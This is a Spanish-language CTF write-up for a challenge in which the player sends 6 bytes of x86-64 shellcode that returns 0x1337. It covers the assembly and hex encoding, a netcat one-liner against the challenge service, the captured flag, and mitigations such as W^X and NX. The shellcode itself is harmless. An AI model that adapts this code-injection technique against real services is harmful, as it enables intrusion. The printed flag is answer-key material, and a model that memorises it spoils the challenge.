# TH-006 — Shellcode Execution

## Resumen

- **Plataforma:** Tropical Hunters CTF
- **Técnica:** Technique 7 — Machine Code Execution
- **Servicio:** `chals.tropicalhunters.com:9008`
- **Arquitectura:** x86-64
- **Binario original:** `shellcode`
- **Longitud del shellcode:** 6 bytes (límite: 16 bytes)
- **Valor de retorno requerido:** `0x1337`
- **Estado:** Completado

## Objetivo

Enviar al servicio una secuencia de hasta 16 bytes de código máquina x86-64 que se ejecute y devuelva exactamente el valor `0x1337`.

## Análisis

La solución utiliza dos instrucciones:

```asm
mov eax, 0x1337
ret
```

Codificación hexadecimal:

```text
B8 37 13 00 00 C3
```

En la arquitectura x86-64, escribir en `EAX` establece el valor de retorno entero en el registro correspondiente. La instrucción `ret` devuelve el control al programa llamador. La secuencia ocupa solo 6 bytes, por debajo del límite de 16.

## Explotación

Comando reproducible desde Termux:

```bash
printf '\\xb8\\x37\\x13\\x00\\x00\\xc3' | nc -w 3 chals.tropicalhunters.com 9008
```

## Evidencia y resultado

El servicio mostró el mensaje de la técnica y devolvió la siguiente bandera después de recibir el shellcode:

```text
TH{yqKOECqoaUb0RvrUUl83xdlx}
```

La ejecución fue confirmada mediante una conexión TCP desde Termux. El binario original se conserva en esta carpeta sin modificaciones.

## Causa raíz y aprendizaje

El reto permite que datos proporcionados por el usuario sean interpretados y ejecutados como instrucciones de máquina. Cuando una aplicación ejecuta código controlado externamente, una entrada de pocos bytes puede alterar directamente el flujo de ejecución y los registros del proceso.

## Mitigaciones

- No ejecutar código máquina recibido desde fuentes no confiables.
- Evitar regiones de memoria simultáneamente escribibles y ejecutables (W^X).
- Aplicar protecciones como NX y políticas de control de flujo cuando corresponda.
- Validar y limitar estrictamente cualquier entrada binaria.
- Aislar procesos que ejecuten código no confiable mediante sandboxing y privilegios mínimos.

## Habilidades practicadas

- Fundamentos de ensamblador x86-64.
- Codificación de instrucciones a bytes de máquina.
- Uso de registros y convenciones de retorno.
- Ejecución controlada de shellcode bajo una restricción de tamaño.
- Interacción con servicios TCP mediante Netcat.
